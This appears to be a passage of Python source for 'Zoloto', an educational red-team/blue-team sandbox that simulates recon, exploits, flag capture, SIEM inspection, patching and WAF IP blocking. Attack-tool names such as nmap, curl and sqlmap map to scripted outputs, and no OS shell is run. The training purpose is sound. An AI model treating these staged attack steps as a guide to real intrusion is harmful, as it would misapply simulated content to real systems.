                technique=f"{target['vuln']['cwe']} · {target['vuln']['mitre']}",
                source_ip=attacker_ip,
            )
            self._set_flow_locked(
                target["id"],
                "exploit",
                "RED",
                f"Live Breach: {attacker_ip} -> {target['domain']} ({target['vuln']['cwe']})",
                ["edge_src", "waf", "gateway", "app", "vault"],
                [
                    {"from": "edge_src", "to": "waf", "label": f"Attack traffic from {attacker_ip}"},
                    {"from": "waf", "to": "gateway", "label": "IP not yet blocked — allowed to gateway"},
                    {"from": "gateway", "to": "app", "label": f"Payload hit vulnerable {target['vuln']['endpoint']}"},
                    {"from": "app", "to": "vault", "label": f"Exploited {target['vuln']['title']} -> Alert raised in SOC!"},
                ],
                f"Automated Red Team abused {target['vuln']['endpoint']} on {target['domain']}. Inspect SIEM and apply a patch!",
                f"siem logs {target['id']}",
            )
        else:
            self._log(
                "RED",
                target["id"],
                f"Probing {target['domain']}",
                "MEDIUM",
                f"Automated Red Team probing {target['domain']} ({target['vuln']['endpoint']}) from {attacker_ip}.",
                technique=target["vuln"]["mitre"],
                source_ip=attacker_ip,
            )
            self._set_flow_locked(
                target["id"],
                "recon",
                "RED",
                f"Suspicious Recon: {attacker_ip} probing {target['domain']}:{target['port']}",
                ["edge_src", "waf", "gateway", "app"],
                [
                    {"from": "edge_src", "to": "waf", "label": f"Scanner {attacker_ip} probing port {target['port']}"},
                    {"from": "waf", "to": "gateway", "label": "Port scan packet reached gateway"},
                    {"from": "gateway", "to": "app", "label": f"Enumerated {target['vuln']['endpoint']}"},
                ],
                f"Attacker IP {attacker_ip} is scanning {target['domain']} before launching an exploit.",
                f"siem logs {target['id']}",
            )

    def _automated_blue_step_locked(self):
        compromised_or_attacked = [
            d for d in DOMAINS
            if self.domains_state[d["id"]]["compromised"] or self.domains_state[d["id"]]["under_attack"]
        ]
        if not compromised_or_attacked:
            return
        target = compromised_or_attacked[0]
        st = self.domains_state[target["id"]]
        ip = st.get("last_attacker_ip")
        if ip and ip not in self.blocked_ips:
            self.blocked_ips.append(ip)
        st["patched"] = True
        st["compromised"] = False
        st["under_attack"] = False
        st["inspected"] = True
        self._log(
            "BLUE",
            target["id"],
            target["blue_action"]["label"],
            "LOW",
            f"Automated Blue Team mitigated {target['domain']}: {target['blue_action']['patch_summary']}",
            technique=target["vuln"]["cwe"],
            source_ip=ip or "",
        )
        self._set_flow_locked(
            target["id"],
            "patch",
            "BLUE",
            f"Blue Team Patched {target['domain']} & Blocked {ip or 'Attacker'}",
            ["vault", "app", "gateway", "waf"],
            [
                {"from": "vault", "to": "app", "label": f"SOC alerted on {target['vuln']['cwe']}"},
                {"from": "app", "to": "gateway", "label": f"Deployed fix: {target['blue_action']['label']}"},
                {"from": "gateway", "to": "waf", "label": f"Added attacker IP {ip or 'source'} to Edge WAF denylist"},
            ],
            f"Blue Team automatically detected the breach on {target['domain']}, patched root cause, and blocked {ip or 'attacker'}.",
            "status",
        )

    def tick(self) -> dict:
        with self._lock:
            if not self.role or not self.auto_running:
                return self._snapshot_locked()
            self.tick_count += 1
            if self.role == "blue":
                self._automated_red_step_locked()
            elif self.role == "normal":
                if self.tick_count % 2 == 1:
                    self._automated_red_step_locked()
                else:
                    self._automated_blue_step_locked()
            elif self.role == "red":
                compromised = [d for d in DOMAINS if self.domains_state[d["id"]]["compromised"]]
                if compromised and self.tick_count % 3 == 0:
                    d = random.choice(compromised)
                    self.domains_state[d["id"]]["alerts"] += 1
                    self._log(
                        "BLUE",
                        d["id"],
                        "SIEM Anomaly Flagged",
                        "MEDIUM",
                        f"Blue Team SOC flagged suspicious activity on {d['domain']}: {d['vuln']['title']}.",
                        technique=d["vuln"]["mitre"],
                    )
            return self._snapshot_locked()

    def _red_recon_locked(self, domain_id: str) -> tuple[str, dict]:
        d = DOMAIN_MAP[domain_id]
        st = self.domains_state[domain_id]
        st["recon_done"] = True
        msg = (
            f"Recon on {d['domain']}: Port {d['port']}/tcp ({d['service']}) open. "
            f"Identified potential {d['vuln']['title']} at {d['vuln']['endpoint']}."
        )
        self._log("RED", domain_id, "Reconnaissance Scan", "INFO", msg, technique="NPath / WaveTrace Recon")
        self._set_flow_locked(
            domain_id,
            "recon",
            "RED",
            f"NPath Recon: Attacker -> {d['domain']}:{d['port']}",
            ["edge_src", "waf", "gateway", "app"],
            [
                {"from": "edge_src", "to": "waf", "label": "TCP SYN port scan packet leaves attacker terminal"},
                {"from": "waf", "to": "gateway", "label": f"Port {d['port']}/tcp is exposed to network"},
                {"from": "gateway", "to": "app", "label": f"Service banner & endpoint {d['vuln']['endpoint']} discovered"},
            ],
            f"Discovery completed: {d['domain']} exposes port {d['port']} ({d['service']}) and endpoint {d['vuln']['endpoint']}.",
            f"wavetrace --sniff {domain_id}",
        )
        return msg, self.last_flow

    def red_recon(self, domain_id: str) -> tuple[dict, str]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        with self._lock:
            msg, _ = self._red_recon_locked(domain_id)
            return self._snapshot_locked(), msg

    def _red_exploit_locked(self, domain_id: str, payload: str = "") -> tuple[dict, dict]:
        d = DOMAIN_MAP[domain_id]
        st = self.domains_state[domain_id]
        if st["patched"]:
            msg = f"Exploit blocked on {d['domain']}: Blue Team already applied '{d['blue_action']['label']}'."
            self._log("BLUE", domain_id, "Exploit Blocked", "LOW", msg, technique=d["vuln"]["cwe"])
            self._set_flow_locked(
                domain_id,
                "blocked",
                "BLUE",
                f"Blocked at App Logic: {d['domain']} Already Patched",
                ["edge_src", "waf", "gateway", "app"],
                [
                    {"from": "edge_src", "to": "waf", "label": "Malicious payload sent by Red Team"},
                    {"from": "waf", "to": "gateway", "label": "Forwarded to service gateway"},
                    {"from": "gateway", "to": "app", "label": f"Rejected by {d['blue_action']['label']}!"},
                ],
                f"Attack failed cleanly because {d['blue_action']['label']} neutralized {d['vuln']['cwe']}.",
                f"status",
            )
            return {"success": False, "message": msg, "flag": None}, self.last_flow

        st["recon_done"] = True
        st["compromised"] = True
        st["under_attack"] = True
        st["alerts"] += 1
        st["captured_flag"] = d["vuln"]["flag"]
        used_payload = (payload or "").strip() or d["vuln"]["sample_payload"]
        msg = f"Exploited {d['domain']} via {d['vuln']['title']} (payload: {used_payload[:80]}) -> Captured {d['vuln']['flag']}"
        self._log("RED", domain_id, f"Exploit: {d['vuln']['title']}", d["vuln"]["severity"], msg, technique=d["vuln"]["mitre"])
        self._set_flow_locked(
            domain_id,
            "exploit",
            "RED",
            f"Exploit Executed: {d['domain']} -> Vault Access ({d['vuln']['flag']})",
            ["edge_src", "waf", "gateway", "app", "vault"],
            [
                {"from": "edge_src", "to": "waf", "label": f"Payload sent: {used_payload[:38]}"},
                {"from": "waf", "to": "gateway", "label": f"Hit {d['domain']} port {d['port']}"},
                {"from": "gateway", "to": "app", "label": f"Triggered {d['vuln']['title']} at {d['vuln']['endpoint']}"},
                {"from": "app", "to": "vault", "label": f"Extracted secret/flag: {d['vuln']['flag']}"},
            ],
            f"{d['vuln']['impact']} Captured {d['vuln']['flag']}.",
            "capture --flag",
        )
        return {"success": True, "message": msg, "flag": d["vuln"]["flag"]}, self.last_flow

    def red_exploit(self, domain_id: str, payload: str = "") -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        with self._lock:
            result, _ = self._red_exploit_locked(domain_id, payload)
            return self._snapshot_locked(), result

    def _blue_inspect_locked(self, domain_id: str) -> tuple[dict, dict]:
        d = DOMAIN_MAP[domain_id]
        st = self.domains_state[domain_id]
        st["inspected"] = True
        if not st.get("last_attacker_ip"):
            st["last_attacker_ip"] = ATTACKER_IPS[hash(domain_id) % len(ATTACKER_IPS)]
        msg = f"Inspected {d['domain']} telemetry: {d['blue_action']['siem_indicator']} | {d['blue_action']['network_indicator']}"
        self._log("BLUE", domain_id, "SIEM & Packet Inspection", "INFO", msg, technique=d["vuln"]["cwe"], source_ip=st["last_attacker_ip"])
        self._set_flow_locked(
            domain_id,
            "inspect",
            "BLUE",
            f"Blue Team Forensics: SIEM & WaveTrace on {d['domain']}",
            ["vault", "app", "gateway", "waf"],
            [
                {"from": "vault", "to": "app", "label": f"Pulled SOC SIEM log: {d['blue_action']['siem_indicator'][:48]}"},
                {"from": "app", "to": "gateway", "label": f"Analyzed wire trace: {d['blue_action']['network_indicator'][:48]}"},
                {"from": "gateway", "to": "waf", "label": f"Traced suspicious attacker IP: {st['last_attacker_ip']}"},
            ],
            f"Root cause identified: {d['vuln']['why_reason']}",
            f"patch apply {domain_id}",
        )
        return {
            "siem": d["blue_action"]["siem_indicator"],
            "network": d["blue_action"]["network_indicator"],
            "why_reason": d["vuln"]["why_reason"],
            "attacker_ip": st["last_attacker_ip"],
        }, self.last_flow

    def blue_inspect(self, domain_id: str) -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        with self._lock:
            details, _ = self._blue_inspect_locked(domain_id)
            return self._snapshot_locked(), details

    def _blue_patch_locked(self, domain_id: str) -> tuple[str, dict]:
        d = DOMAIN_MAP[domain_id]
        st = self.domains_state[domain_id]
        st["patched"] = True
        st["compromised"] = False
        st["under_attack"] = False
        st["inspected"] = True
        msg = f"Patched {d['domain']}: {d['blue_action']['patch_summary']}"
        self._log("BLUE", domain_id, d["blue_action"]["label"], "LOW", msg, technique=d["vuln"]["cwe"])
        target_ip = st.get("last_attacker_ip") or ATTACKER_IPS[0]
        self._set_flow_locked(
            domain_id,
            "patch",
            "BLUE",
            f"Patch Deployed: {d['blue_action']['label']} on {d['domain']}",
            ["vault", "app", "gateway"],
            [
                {"from": "vault", "to": "app", "label": "SOC pushed validated fix to application handler"},
                {"from": "app", "to": "gateway", "label": f"Sealed {d['vuln']['cwe']} on {d['vuln']['endpoint']}"},
            ],
            d["blue_action"]["patch_summary"],
            f"waf block {target_ip}",
        )
        return msg, self.last_flow

    def blue_patch(self, domain_id: str) -> tuple[dict, str]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        with self._lock:
            msg, _ = self._blue_patch_locked(domain_id)
            return self._snapshot_locked(), msg

    def _blue_block_ip_locked(self, ip: str, domain_id: str = "status") -> tuple[str, dict]:
        ip = (ip or "").strip()
        if not ip or len(ip) > 45:
            raise ValueError("Valid attacker IP required.")
        if ip not in self.blocked_ips:
            self.blocked_ips.append(ip)
        for _d_id, st in self.domains_state.items():
            if st.get("last_attacker_ip") == ip:
                st["under_attack"] = False
        msg = f"Blocked attacker IP {ip} at Zoloto edge WAF."
        self._log("BLUE", domain_id if domain_id in DOMAIN_MAP else "status", "WAF IP Block", "LOW", msg, source_ip=ip)
        self._set_flow_locked(
            domain_id if domain_id in DOMAIN_MAP else "status",
            "block",
            "BLUE",
            f"Edge Firewall Shield Active: Blocked {ip}",
            ["edge_src", "waf"],
            [
                {"from": "edge_src", "to": "waf", "label": f"Future packets from {ip} dropped cleanly at Edge WAF"},
            ],
            f"Perimeter updated: {ip} can no longer probe or exploit any of the 15 Zoloto domains.",
            "status",
        )
        return msg, self.last_flow

    def blue_block_ip(self, ip: str) -> tuple[dict, str]:
        with self._lock:
            msg, _ = self._blue_block_ip_locked(ip)
            return self._snapshot_locked(), msg

    def normal_interact(self, domain_id: str, query: str = "") -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            q_clean = (query or "").strip()[:100]
            action_text = f"Searched '{q_clean}'" if q_clean else f"Accessed {d['name']}"
            self._log("USER", domain_id, action_text, "INFO", f"Normal user {action_text.lower()} on {d['domain']}.")
            results = d["normal_data"].get("sample_results", [])
            if q_clean and results:
                filtered = [
                    r for r in results
                    if q_clean.lower() in r["title"].lower() or q_clean.lower() in r["snippet"].lower()
                ]
                results = filtered or results
            self._set_flow_locked(
                domain_id,
                "user",
                "USER",
                f"Employee Request -> {d['domain']}",
                ["edge_src", "waf", "gateway", "app"],
                [
                    {"from": "edge_src", "to": "waf", "label": f"Legitimate employee session ({action_text})"},
                    {"from": "waf", "to": "gateway", "label": f"Allowed cleanly through Edge WAF"},
                    {"from": "gateway", "to": "app", "label": f"Served response from {d['name']}"},
                ],
                f"Normal traffic hits {d['domain']}; watch how Red probes & Blue defenses interact around live users.",
                f"ping {domain_id}",
            )
            return self._snapshot_locked(), {"query": q_clean, "results": results}

    def _resolve_domain_from_args(self, tokens: list[str], default_domain_id: str) -> str:
        for tok in tokens:
            clean = tok.lower().strip().rstrip("/")
            clean = clean.removeprefix("https://").removeprefix("http://")
            clean = clean.split("/")[0].split(":")[0]
            if clean in DOMAIN_MAP:
                return clean
            for d in DOMAINS:
                if d["domain"].lower() == clean:
                    return d["id"]
        return default_domain_id

    def run_terminal(self, domain_id: str, raw_command: str) -> dict:
        """
        Isolated educational terminal command simulator for Zoloto Red Team, Blue Team,
        and Normal Student practice. Never runs OS shells. Returns stdout lines, structured
        node-to-node flow_trace, and updated sandbox snapshot.
        """
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        cmd_str = (raw_command or "").strip()[:300]
        if not cmd_str:
            raise ValueError("Enter a command or type `help` to see guided steps.")

        try:
            tokens = shlex.split(cmd_str)
        except ValueError:
            tokens = cmd_str.split()

        verb = tokens[0].lower()
        args = tokens[1:]

        with self._lock:
            target_id = self._resolve_domain_from_args(args, domain_id)
            d = DOMAIN_MAP[target_id]
            st = self.domains_state[target_id]
            role = self.role or "normal"
            output: list[str] = []
            exit_code = 0

            if verb in {"help", "?", "man"}:
                output = [
                    f"=== ZOLOTO ISOLATED CYBER TERMINAL ({role.upper()} MODE) ===",
                    f"Active Target: {d['domain']} ({d['name']} · TCP/{d['port']})",
                    "",
                    "Beginner Guided Commands:",
                ]
                if role == "red":
                    output.extend([
                        f"  1. npath --scan {target_id}          -> Discover open port & vulnerable endpoint",
                        f"  2. wavetrace --sniff {target_id}     -> Inspect wire traffic & payload pattern",
                        f"  3. exploit {target_id}               -> Launch isolated attack on {d['vuln']['endpoint']}",
                        f"  4. capture --flag                 -> Verify captured ZOLOTO flag",
                        "  Extra: status | help | clear",
                    ])
                elif role == "blue":
                    suggested_ip = st.get("last_attacker_ip") or "198.51.100.77"
                    output.extend([
                        f"  1. siem logs {target_id}             -> Read SOC alerts & find attacker IP",
                        f"  2. wavetrace --inspect {target_id}   -> Analyze suspicious packet payload",
                        f"  3. patch apply {target_id}           -> Seal root cause ({d['blue_action']['label']})",
                        f"  4. waf block {suggested_ip}       -> Block attacker IP at Edge WAF",
                        "  Extra: status | help | clear",
                    ])
                else:
                    output.extend([
                        f"  1. ping {target_id}                  -> Send normal user request through Zoloto",
                        f"  2. status                         -> Check which domains Red/Blue have touched",
                        f"  3. siem logs {target_id}             -> Peek inside SOC telemetry as a student",
                        "  Extra: tick | help | clear",
                    ])
                return {
                    "command": cmd_str,
                    "exit_code": 0,
                    "lines": output,
                    "flow_trace": self.last_flow,
                    "state": self._snapshot_locked(),
                }

            if verb in {"status", "whoami", "info"}:
                output = [
                    f"[*] Operator Role   : {role.upper()}",
                    f"[*] Focus Domain    : {d['domain']} ({d['service']} · TCP/{d['port']})",
                    f"[*] Vuln Class      : {d['vuln']['title']} ({d['vuln']['cwe']} / {d['vuln']['owasp']})",
                    f"[*] Domain Status   : {'PATCHED' if st['patched'] else 'COMPROMISED' if st['compromised'] else 'UNDER ATTACK' if st['under_attack'] else 'UNPATCHED / MONITORING'}",
                    f"[*] Attacker IP     : {st.get('last_attacker_ip') or 'None recorded yet'}",
                    f"[*] Captured Flag   : {st.get('captured_flag') or 'Not captured yet'}",
                    f"[*] Edge WAF Blocks : {', '.join(self.blocked_ips) if self.blocked_ips else 'None'}",
                ]
                return {
                    "command": cmd_str,
                    "exit_code": 0,
                    "lines": output,
                    "flow_trace": self.last_flow,
                    "state": self._snapshot_locked(),
                }

            if verb in {"npath", "nmap", "recon", "scan"}:
                msg, flow = self._red_recon_locked(target_id)
                output = [
                    f"[*] Starting isolated NPath scan against {d['domain']} ({d['port']}/tcp)...",
                    f"[+] Host {d['domain']} is UP (0.002s latency inside Zoloto sandbox)",
                    f"    PORT       STATE  SERVICE",
                    f"    {d['port']}/tcp   open   {d['service']}",
                    f"[!] Finding  : {d['vuln']['title']} ({d['vuln']['cwe']})",
                    f"[!] Endpoint : {d['vuln']['endpoint']}",
                    f"[->] Flow    : Attacker -> Edge WAF -> Gateway ({d['domain']}) -> Handler",
                    f"[NEXT] Run: wavetrace --sniff {target_id}",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

            if verb in {"wavetrace", "tshark", "sniff"} or ("--sniff" in args) or ("--inspect" in args):
                if "--inspect" in args or role == "blue":
                    details, flow = self._blue_inspect_locked(target_id)
                    output = [
                        f"[*] Capturing live WaveTrace telemetry on {d['domain']}:{d['port']}...",
                        f"[+] Wire Alert : {details['network']}",
                        f"[+] SIEM Alert : {details['siem']}",
                        f"[+] Attacker IP: {details['attacker_ip']}",
                        f"[WHY]          : {details['why_reason']}",
                        f"[NEXT] Run: patch apply {target_id}",
                    ]
                    return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

                st["recon_done"] = True
                self._log("RED", target_id, "WaveTrace Sniff", "INFO", f"Sniffed protocol traffic on {d['domain']}:{d['port']}.")
                self._set_flow_locked(
                    target_id,
                    "sniff",
                    "RED",
                    f"WaveTrace Wire Capture on {d['domain']}:{d['port']}",
                    ["gateway", "app", "vault"],
                    [
                        {"from": "gateway", "to": "app", "label": f"Observed plaintext/request schema on {d['vuln']['endpoint']}"},
                        {"from": "app", "to": "vault", "label": f"Payload pattern matched: {d['vuln']['sample_payload'][:44]}"},
                    ],
                    f"WaveTrace revealed exact exploit shape ({d['vuln']['sample_payload']}) on {d['vuln']['endpoint']}.",
                    f"exploit {target_id}",
                )
                output = [
                    f"[*] WaveTrace listening on Zoloto interface zoloto0 ({d['domain']}:{d['port']})...",
                    f"[+] Captured 12 packets | Service: {d['service']}",
                    f"[!] Weak Endpoint : {d['vuln']['endpoint']}",
                    f"[!] Sample Input  : {d['vuln']['sample_payload']}",
                    f"[NEXT] Try exploit: exploit {target_id}",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": self.last_flow, "state": self._snapshot_locked()}

            if verb in {"exploit", "attack", "curl", "sqlmap", "redis-cli", "ftp", "ssh"}:
                payload = ""
                if "--payload" in args:
                    idx = args.index("--payload")
                    if idx + 1 < len(args):
                        payload = " ".join(args[idx + 1:])
                elif len(args) > 1:
                    payload = " ".join(a for a in args if a != target_id and not a.startswith("-"))
                res, flow = self._red_exploit_locked(target_id, payload)
                if res["success"]:
                    output = [
                        f"[*] Crafting {d['vuln']['cwe']} payload for {d['domain']} ({d['vuln']['endpoint']})...",
                        f"[+] Payload accepted by unpatched handler -> Traversing App -> Vault!",
                        f"[FLAG CAPTURED] {res['flag']}",
                        f"[WHY] {d['vuln']['why_reason']}",
                        f"[IMPACT] {d['vuln']['impact']}",
                        "[NEXT] Try: capture --flag (or switch to Blue Team to patch it!)",
                    ]
                else:
                    exit_code = 1
                    output = [
                        f"[*] Sending payload to {d['domain']} ({d['vuln']['endpoint']})...",
                        f"[BLOCKED] {res['message']}",
                        "[->] Security controls prevented compromise at Node 4 (App Handler).",
                    ]
                return {"command": cmd_str, "exit_code": exit_code, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

            if verb in {"capture", "flag"}:
                if st.get("captured_flag"):
                    output = [
                        f"[+] Verified Flag for {d['domain']}: {st['captured_flag']}",
                        f"[*] Technique Used: {d['vuln']['technique']}",
                    ]
                else:
                    exit_code = 1
                    output = [
                        f"[!] No flag captured on {d['domain']} yet.",
                        f"[NEXT] Run `npath --scan {target_id}` followed by `exploit {target_id}`.",
                    ]
                return {"command": cmd_str, "exit_code": exit_code, "lines": output, "flow_trace": self.last_flow, "state": self._snapshot_locked()}

            if verb in {"siem", "alerts", "logs", "inspect"}:
                details, flow = self._blue_inspect_locked(target_id)
                output = [
                    f"[*] Querying Zoloto SOC SIEM for {d['domain']}...",
                    f"[ALERT] {details['siem']}",
                    f"[WIRE]  {details['network']}",
                    f"[SRC]   Tracked Attacker IP: {details['attacker_ip']}",
                    f"[WHY]   {details['why_reason']}",
                    f"[NEXT]  Seal the bug now: patch apply {target_id}",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

            if verb in {"patch", "fix", "remediate"}:
                msg, flow = self._blue_patch_locked(target_id)
                ip_hint = st.get("last_attacker_ip") or ATTACKER_IPS[0]
                output = [
                    f"[*] Deploying defensive patch to {d['domain']}...",
                    f"[OK]  {msg}",
                    f"[*]   Node 4 (App Logic) is now hardened against {d['vuln']['cwe']}.",
                    f"[NEXT] Block attacker perimeter access: waf block {ip_hint}",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

            if verb in {"waf", "block", "iptables"}:
                ip = ""
                for tok in args:
                    if tok.lower() not in {"block", "allow", "deny", "<attacker_ip>"} and "." in tok:
                        ip = tok
                        break
                if not ip:
                    ip = st.get("last_attacker_ip") or ATTACKER_IPS[hash(target_id) % len(ATTACKER_IPS)]
                msg, flow = self._blue_block_ip_locked(ip, target_id)
                output = [
                    f"[*] Updating Zoloto Edge WAF policy...",
                    f"[OK]  {msg}",
                    f"[->] Any further traffic from {ip} is dropped at Node 2 (Edge WAF).",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": flow, "state": self._snapshot_locked()}

            if verb in {"ping", "visit", "browse", "search"}:
                q = " ".join(a for a in args if a != target_id) or f"Check {d['name']}"
                snap, _details = self.normal_interact(target_id, q)
                output = [
                    f"[*] Sending normal employee HTTPS request to {d['domain']}...",
                    f"[OK]  200 OK from {d['name']} (TCP/{d['port']})",
                    f"[->] Flow: Employee -> Edge WAF -> Gateway -> {d['name']} Handler",
                ]
                return {"command": cmd_str, "exit_code": 0, "lines": output, "flow_trace": self.last_flow, "state": snap}

            if verb == "tick":
                snap = self.tick()
                return {
                    "command": cmd_str,
                    "exit_code": 0,
                    "lines": ["[*] Stepped automated simulation engine 1 tick."],
                    "flow_trace": self.last_flow,
                    "state": snap,
                }

            suggestion = f"npath --scan {target_id}" if role == "red" else f"siem logs {target_id}" if role == "blue" else f"ping {target_id}"
            return {
                "command": cmd_str,
                "exit_code": 1,
                "lines": [
                    f"[!] Unknown sandbox command '{verb}'. No host shell commands are permitted.",
                    f"[TIP] Type `help` or try: `{suggestion}`",
                ],
                "flow_trace": self.last_flow,
                "state": self._snapshot_locked(),
            }

    def _snapshot_locked(self) -> dict:
        compromised_count = sum(1 for s in self.domains_state.values() if s["compromised"])
        patched_count = sum(1 for s in self.domains_state.values() if s["patched"])
        under_attack_count = sum(1 for s in self.domains_state.values() if s["under_attack"])

        penalty = compromised_count * 12 + under_attack_count * 4
        bonus = patched_count * 2
        posture = max(0, min(100, 70 - penalty + bonus)) if compromised_count or patched_count or under_attack_count else 70
        if patched_count == len(DOMAINS) and compromised_count == 0:
            posture = 100

        if posture >= 90:
            grade = "A"
        elif posture >= 75:
            grade = "B"
        elif posture >= 55:
            grade = "C"
        elif posture >= 35:
            grade = "D"
        else:
            grade = "F"

        domains_out = []
        for d in DOMAINS:
            st = self.domains_state[d["id"]]
            domains_out.append({
                **d,
                "state": dict(st),
            })

        return {
            "role": self.role,
            "guided": self.guided,
            "auto_running": self.auto_running,
            "tick_count": self.tick_count,
            "blocked_ips": list(self.blocked_ips),
            "last_flow": dict(self.last_flow),
            "stats": {
                "total_domains": len(DOMAINS),
                "compromised": compromised_count,
                "patched": patched_count,
                "under_attack": under_attack_count,
                "posture_score": posture,
                "grade": grade,
            },
            "domains": domains_out,
            "events": list(self.events),
        }

    def snapshot(self) -> dict:
        with self._lock:
            return self._snapshot_locked()


ZOLOTO_SANDBOX = ZolotoSandbox()
